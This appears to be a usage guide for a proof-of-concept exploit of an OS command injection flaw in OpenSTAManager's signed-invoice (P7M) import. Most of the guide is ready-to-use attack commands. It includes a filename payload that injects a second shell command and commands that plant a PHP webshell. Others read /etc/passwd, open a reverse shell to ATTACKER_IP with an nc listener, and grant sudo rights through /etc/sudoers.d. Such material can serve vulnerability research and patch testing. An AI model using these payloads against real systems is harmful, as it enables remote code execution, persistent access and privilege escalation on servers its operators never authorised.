# CVE-2025-69212 POC Usage Guide

## What is this vulnerability?

OpenSTAManager has an **OS Command Injection** in P7M (signed XML) file processing.

## How to use the POC

### Requirements
```bash
pip install requests
```

### Basic usage - Create a webshell

```bash
python3 cve_2025_69212_poc.py \
  -u http://target:8081 \
  -c "your_phpsessid_here" \
  -cmd 'cd files && echo "<?php system(\$_GET[\"c\"]); ?>" > shell.php'
```

### Get your PHPSESSID

1. Login to OpenSTAManager
2. Open DevTools (F12)
3. Go to Storage → Cookies → Find `PHPSESSID`
4. Copy the value

---

## Understanding the payload

The magic happens in the filename itself:

```python
malicious_filename = f'invoice.p7m";{command};echo ".p7m'
```

When this gets injected into the exec() command:

**Before (vulnerable code):**
```php
exec('openssl smime -verify -in "' . $file . '" -out ...', $output);
```

**What actually runs (our injection):**
```php
exec('openssl smime -verify -in "invoice.p7m";CD_COMMAND;echo ".p7m" -out ...', $output);
```

The quotes close early, our command runs, then we reopen quotes to avoid syntax errors.

---

## Examples

### Example 1: Create a webshell
```bash
python3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && echo "<?php system(\$_GET[\"c\"]); ?>" > rce.php'
```

Then access it:
```bash
curl "http://localhost:8081/files/rce.php?c=id"
curl "http://localhost:8081/files/rce.php?c=whoami"
```

### Example 2: Read files
```bash
python3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && cat /etc/passwd > passwd.txt'
```

### Example 3: Reverse shell
```bash
python3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

(Listen on attacker: `nc -lvnp 4444`)

### Example 4: Add yourself to sudoers
```bash
python3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'echo "www-data ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers.d/www-data'
```

## Verification

After running the exploit with webshell command:
   ```bash
   curl "http://target:8081/files/shell.php?c=id"
  ```

---

## Timeline
- **CVE ID:** CVE-2025-69212
- **CVSS Score:** Critical (9.8)
- **Affected:** OpenSTAManager <= 2.9.8
- **Entry Point:** importFE_ZIP plugin (invoice imports)
- **Requires:** Authenticated user
- **Impact:** Full RCE as web server user

---

## References
- https://github.com/lukasz-rybak/CVE-2025-69212
- https://github.com/devcode-it/openstamanager/security/advisories/GHSA-25fp-8w8p-mx36

---

## Disclaimer
This POC is for authorized security testing and educational purposes only. Unauthorized access to computer systems is illegal.
